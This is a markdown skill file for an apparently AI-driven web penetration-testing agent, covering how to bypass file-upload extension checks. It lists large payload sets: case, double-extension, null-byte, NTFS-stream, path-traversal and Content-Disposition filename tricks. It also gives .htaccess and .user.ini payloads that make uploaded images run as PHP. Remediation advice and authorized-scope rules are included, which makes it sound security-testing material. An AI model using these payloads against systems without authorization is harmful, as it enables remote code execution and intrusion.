---
skill: file-extension-validation-bypass
name: File Extension Validation Bypass Testing
version: 1.0.0
category: file
severity: critical
owasp: [A04:2021]
cwe: [CWE-434, CWE-178]
tags: [vapt, file, upload, extension, bypass]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents]
inputs: [target, upload_endpoint, file_field, target_runtime]
outputs: [findings.json, poc/, evidence/]
---

# File Extension Validation Bypass

## Purpose
Bypass extension checks (denylist or allowlist) to upload an
executable / malicious file that the server accepts.

## When to Use
- `75`/`76` confirm extension validation is the primary control.
- Denylist blocks `.php` → try variants.
- Allowlist blocks `.php` → try double-extension / polyglot.

## Preconditions & Signals
- Upload accepts `.txt`, `.jpg`, `.png`, `.pdf`.
- Upload rejects `.php`, `.jsp`, `.asp`, `.exe` (denylist) OR rejects
  everything except allowlist.
- Runtime hints: `.php` → PHP server, `.jsp` → Tomcat, `.asp` → IIS.

## Agent Workflow
1. **Map the check**: send `.txt` (accept), `.php` (reject), `.php.bak`
   (accept?) — determine denylist vs allowlist.
2. **Case manipulation**: `.PhP`, `.PHP`, `.pHp`.
3. **Double extension**: `.php.jpg`, `.jpg.php`, `.php.png`.
4. **Trailing characters**: `.php.`, `.php `, `.php%00`, `.php\x00`,
   `.php.`, `.php::$DATA`, `.php;`, `.php%20`.
5. **Hidden extensions**: `.php.jpg` served as image by Apache but
   executes on misconfig, `.php.` on Windows strips trailing dot.
6. **Multiple dots**: `.php..jpg`, `.jpg.php.jpg`.
7. **Alternate PHP extensions**: `.php3`, `.php4`, `.php5`, `.php7`,
   `.phtml`, `.pht`, `.phar`, `.phps`, `.inc`.
8. **Alternate JSP extensions**: `.jspx`, `.jspf`, `.jspa`.
9. **Alternate ASP extensions**: `.asa`, `.cer`, `.cdx`, `.aspx`,
   `.ashx`, `.asmx`, `.aspq`, `.axd`, `.cshtml`.
10. **Alternate Python extensions**: `.py`, `.pyc`, `.pyo`, `.pyd`.
11. **Alternate Perl**: `.pl`, `.pm`, `.cgi`.
12. **Alternate Ruby**: `.rb`, `.erb`.
13. **Alternate HTTP handler**: `.htaccess` (Apache — can execute
    other extensions).
14. **`.user.ini`** (PHP — can set config).
15. **Whitespace / null**: `.php `, `.php\t`, `.php\n`, `.php\r`,
    `.php\x00`, `.php%00`.
16. **Unicode**: `.php．` (fullwidth period), `.php` with unicode
    homoglyphs.
17. **Case + null byte combo**: `.PhP%00.jpg`.
18. **Trailing slash**: `.php/.jpg`.
19. **Trailing dot on Windows**: `.php.`.
20. **Alternative data streams (NTFS)**: `.php::$DATA`,
    `.php::$INDEX_ALLOCATION`.
21. **`..` in filename**: `..php`, `php.`, `php..`, `..php.`.
22. **URL-encoded**: `.php%00`, `.php%20`, `.php%0a`, `.p%68p`,
    `%2ephp`, `.%70hp`.
23. **Double URL-encoded**: `.php%2500`.
24. **Null-byte injection via body**: some frameworks truncate at
    null byte.
25. **Filename parameter vs body**: send `filename="evil.php"` in
    Content-Disposition; body is PHP.
26. **Multiple `filename` params** (parameter pollution).
27. **`Content-Disposition` injection**: `filename="evil.php"`.
28. **Case of `filename`**: `FILENAME=`, `FileName=`.
29. **RFC 5987 encoding**: `filename*=UTF-8''evil.php`.
30. **Path injection**: `filename="../../evil.php"`.
31. **Unicode escapes**: `filename="\u0065vil.php"`.
32. **Confirm**: file stored with executable extension (or retrievable
    as executable) and executes on fetch.

## Payload Library

**Case variants**
```
evil.PhP
evil.PHP
evil.pHp
evil.Php
```

**Double extension**
```
evil.php.jpg
evil.jpg.php
evil.php.png
evil.png.php
evil.php.bak
evil.bak.php
evil.php.txt
```

**Trailing chars (Windows / Linux)**
```
evil.php.
evil.php 
evil.php\t
evil.php\n
evil.php\r
evil.php\x00
evil.php%00
evil.php;.
evil.php::$DATA
evil.php::$INDEX_ALLOCATION
evil.php/.jpg
```

**Alternate PHP extensions**
```
evil.php
evil.php3
evil.php4
evil.php5
evil.php7
evil.phtml
evil.pht
evil.phar
evil.phps
evil.inc
evil.phtm
evil.phtm
```

**Alternate JSP / ASP / ASPX extensions**
```
evil.jsp
evil.jspx
evil.jspf
evil.jspa
evil.asp
evil.aspx
evil.asa
evil.cer
evil.cdx
evil.ashx
evil.asmx
evil.aspq
evil.axd
evil.cshtml
```

**Alternate back-end extensions**
```
evil.py
evil.pyc
evil.pl
evil.rb
evil.cgi
evil.sh
evil.exe
evil.dll
```

**HTTP server config files**
```
.htaccess
.htpasswd
.user.ini
.web.config
php.ini
```

**`.htaccess` payload (Apache — allow PHP in .jpg)**
```
AddType application/x-httpd-php .jpg
```

**`.user.ini` payload (PHP-FPM)**
```
auto_prepend_file=evil.jpg
```

**Whitespace / null**
```
evil.php%20
evil.php%09
evil.php%0a
evil.php%0d
evil.php%00
evil.php%2500
```

**URL encoding**
```
evil.%70hp
evil.p%68p
evil.%2ephp
evil%2ephp
%65vil.php
evil.php%00.jpg
```

**Unicode variants**
```
evil.php．              (fullwidth period)
evil.php。              (ideographic full stop)
evil.php%u002e          (IIS unicode)
evil.php%C0%AE          (overlong dot)
```

**Path injection**
```
filename="../../evil.php"
filename="../evil.php"
filename="....//....//evil.php"
filename="..%2f..%2fevil.php"
filename="/tmp/evil.php"
```

**Parameter pollution**
```
Content-Disposition: form-data; name="file"; filename="evil.php"; filename="evil.jpg"
```
(Server may use first or last — try to bypass allowlist.)

**RFC 5987 encoding**
```
Content-Disposition: form-data; name="file"; filename*=UTF-8''evil.php
```

**Filename case**
```
Content-Disposition: form-data; name="file"; FILENAME="evil.php"
Content-Disposition: form-data; name="file"; FileName="evil.php"
```

**Content-Disposition with LF injection**
```
filename="evil.php\r\nX-Injected: 1"
```

**Extension in query vs filename**
```
POST /upload?filename=evil.php
```
(vs Content-Disposition — some apps use query for extension.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| `.php.jpg` accepted, executes on fetch | Bypass confirmed |
| `.phtml` accepted, executes | Alternate extension bypass |
| `.php.` accepted (Windows) | Trailing-dot bypass |
| `.php%00.jpg` accepted | Null-byte bypass |
| `.htaccess` accepted | Config-file upload → escalation |
| `.user.ini` accepted | PHP-FPM config |
| Case variants accepted | Case-insensitive check missing |

## False Positives
- File accepted but renamed with safe extension.
- File accepted but stored outside webroot.
- File accepted but never served (dead drop).
- WAF blocks.
- 200 response but file not saved.

## Burp MCP Hooks
- `set_active_editor_contents` for building multipart requests with
  manipulated `filename` field.
- `send_http1_request` for each variant.
- `get_proxy_history` to compare accepted/rejected responses.

## Reporting
Endpoint, bypass technique, payload filename, retrieval + execution
proof, impact (RCE), CVSS.

## Remediation
- Extension allowlist (lowercase, exact match).
- Reject filenames with multiple dots.
- Reject trailing dots / spaces.
- Reject null bytes.
- Reject paths (`/`, `\`, `..`).
- Validate filename with strict regex (`^[a-zA-Z0-9_-]+\.(jpg|png|pdf)$`).
- Rename files (random UUID + correct extension).
- Store outside webroot.
- Disable directory-level handler registration (`.htaccess`
  `AllowOverride None` for upload dir).
- Content inspection (magic bytes).
- Test filename handling on both Windows and Linux for edge cases.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless webshell payloads.
- Clean up uploaded files.
- Log every request.

## References
- OWASP: "File Upload Cheat Sheet"
- CWE-434 / CWE-178
- "File Upload Bypass" research
- PortSwigger: "File upload vulnerabilities"

## Card

```markdown
---
skill: file-extension-validation-bypass
card: true
full: full/77-file-extension-validation-bypass.md
severity: critical
---
# File Extension Validation Bypass — Card

## Purpose
Bypass extension denylist / allowlist to upload executable files.

## Load when
- Upload rejects `.php` / `.jsp` / `.asp`
- Need to prove extension check is bypassable

## Signals
- `.txt` accepted, `.php` rejected → denylist check
- `.jpg` accepted, `.php` rejected → allowlist check
- File retrieval serves raw content

## Top payloads
| Technique | Filename |
|---|---|
| Case | `evil.PhP` |
| Double ext | `evil.php.jpg` |
| Alt PHP | `evil.phtml`, `evil.php5`, `evil.phar` |
| Trailing dot | `evil.php.` (Windows) |
| Null byte | `evil.php%00.jpg` |
| Alt JSP | `evil.jspx`, `evil.jspf` |
| Alt ASP | `evil.aspx`, `evil.ashx` |
| Config | `.htaccess` (Apache) |

## MCP tools
`set_active_editor_contents` (multipart), `send_http1_request`,
`get_proxy_history`.

## Confirmed when
- Malicious extension accepted AND file executes on fetch
- `.htaccess` accepted → escalation to RCE

## Load full skill for
- Full alternate extension list per runtime
- Unicode / overlong encoding bypasses
- Parameter pollution in Content-Disposition

## Cross-refs
- MIME bypass → `78` · Unrestricted upload → `75`
- Malicious upload → `76`
```